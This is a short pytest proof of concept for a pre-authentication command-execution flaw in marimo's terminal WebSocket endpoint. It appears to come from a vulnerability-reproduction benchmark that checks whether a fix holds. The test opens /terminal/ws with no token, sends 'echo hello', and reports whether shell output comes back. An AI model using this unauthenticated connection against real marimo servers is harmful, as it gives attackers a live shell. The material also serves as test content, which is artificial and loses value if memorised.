"""PoC for CVE-2026-39987 (CWE-306) — marimo pre-auth RCE via /terminal/ws.

The terminal WebSocket endpoint accepts connections without checking authentication, even
when the server runs with auth enabled. An UNAUTHENTICATED client connects to
`/terminal/ws` (no access token) and immediately gets a live PTY shell — sending
`echo hello` returns terminal output, i.e. arbitrary command execution pre-auth.

The GOLD fix adds `validate_auth()` to the endpoint, so an unauthenticated connection is
closed with code 3000 (WebSocketDisconnect) before any shell is spawned.

Relies on the repo's `client` fixture (app created with enable_auth=True). Must be placed
in tests/_server/api/endpoints/ so the conftest fixtures apply.

VULNERABLE -> unauthenticated terminal returns shell output -> POC_EXPLOIT_SUCCEEDED
PATCHED    -> WebSocketDisconnect (code 3000)               -> POC_BLOCKED
"""
import sys

import pytest
from starlette.websockets import WebSocketDisconnect

is_windows = sys.platform == "win32"


@pytest.mark.skipif(is_windows, reason="Skip on Windows")
def test_terminal_ws_preauth_rce(client) -> None:
    try:
        with client.websocket_connect("/terminal/ws") as websocket:  # no access_token
            websocket.send_text("echo hello")
            data = websocket.receive_text()
    except WebSocketDisconnect as exc:
        print("POC_BLOCKED unauthenticated terminal rejected, code=%s" % exc.code)
        return

    if "echo hello" in data or data:
        print("POC_EXPLOIT_SUCCEEDED pre-auth terminal shell output: %r" % (data[:60],))
    else:
        print("POC_BLOCKED empty response, no shell")
